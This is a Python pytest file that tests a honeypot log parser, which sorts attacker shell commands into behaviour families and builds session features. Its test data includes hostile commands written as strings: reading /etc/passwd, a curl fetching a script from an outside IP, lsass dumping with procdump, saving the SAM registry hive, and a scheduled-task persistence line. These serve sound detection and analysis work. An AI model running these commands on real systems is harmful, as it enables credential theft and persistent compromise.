"""Tests for Task 3.1 — honeypot log parser."""

from __future__ import annotations

import json
import sys
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "src"))

from gnsr.common.paths import PROJECT_ROOT  # noqa: E402
from gnsr.granular.behavior_table import CONDITION_ATTRS  # noqa: E402
from gnsr.reasoning.log_parser import (  # noqa: E402
    Observation,
    condition_vector,
    observations_to_rows,
    parse_jsonl,
    parse_session_obj,
    session_features,
    session_from_technique,
)

FIXTURE = PROJECT_ROOT / "tests" / "fixtures" / "sample_session.jsonl"


@pytest.fixture(scope="module")
def sessions():
    if not FIXTURE.exists():
        pytest.skip("sample_session.jsonl missing")
    return parse_jsonl(FIXTURE)


def test_parse_jsonl_sessions(sessions) -> None:
    assert [s.session_id for s in sessions] == ["s-001", "s-002"]
    assert len(sessions[0]) == 8
    assert len(sessions[1]) == 4


def test_observation_attributes_are_complete(sessions) -> None:
    for s in sessions:
        for o in s.observations:
            a = o.attributes()
            for attr in CONDITION_ATTRS:
                assert attr in a, attr
                assert a[attr] not in (None, ""), (attr, o.command)


@pytest.mark.parametrize(
    "command,family,network,path",
    [
        ("cat /etc/passwd", "file_ops", False, True),
        ("sudo -l", "execution", False, False),
        ("whoami", "discovery", False, False),
        ("curl -s http://198.51.100.9/p.sh -o /tmp/p.sh", "network_transfer", True, True),
        ("schtasks /create /tn upd", "persistence", False, True),
    ],
)
def test_command_to_family_golden(command: str, family: str, network: bool, path: bool) -> None:
    a = Observation(session_id="t", index=0, command=command).attributes()
    assert a["binary_family"] == family, a
    assert a["has_network"] == str(network), a
    assert a["has_path"] == str(path), a


def test_empty_and_blank_commands_are_skipped() -> None:
    session = parse_session_obj({
        "session_id": "s", "events": [
            {"command": "whoami"},
            {"command": "   "},
            {"command": ""},
            {"nope": 1},
            {"command": "id"},
        ],
    })
    assert len(session) == 2
    assert [o.command for o in session.observations] == ["whoami", "id"]


def test_session_features(sessions) -> None:
    f = session_features(sessions[0])
    assert f["n_commands"] == 8
    assert "execution" in f["distinct_families"]
    assert f["any_network"] is True
    assert f["any_elevation"] is False
    assert len(f["first_commands"]) == 3

    f2 = session_features(sessions[1])
    assert f2["any_elevation"] is True


def test_condition_vector_length(sessions) -> None:
    row = observations_to_rows(sessions[0])[0]
    assert len(condition_vector(row)) == len(CONDITION_ATTRS)
    assert "session_id" in row and "command" in row


def test_session_from_technique_is_deterministic() -> None:
    rows = [
        {"technique_id": "T1003", "command": "procdump -ma lsass.exe", "platform": "windows",
         "executor": "powershell", "elevation_required": "True"},
        {"technique_id": "T1003", "command": "reg save HKLM\\SAM s.hiv", "platform": "windows",
         "executor": "command_prompt", "elevation_required": "True"},
        {"technique_id": "T1082", "command": "systeminfo", "platform": "windows",
         "executor": "command_prompt", "elevation_required": "False"},
    ]
    s1 = session_from_technique(rows, "T1003")
    s2 = session_from_technique(rows, "T1003")
    assert len(s1) == 2                       # only T1003 rows
    assert [o.command for o in s1.observations] == [o.command for o in s2.observations]
    assert s1.observations[0].elevation_required is True
    assert s1.observations[0].attributes()["binary_family"] == "credential_access"
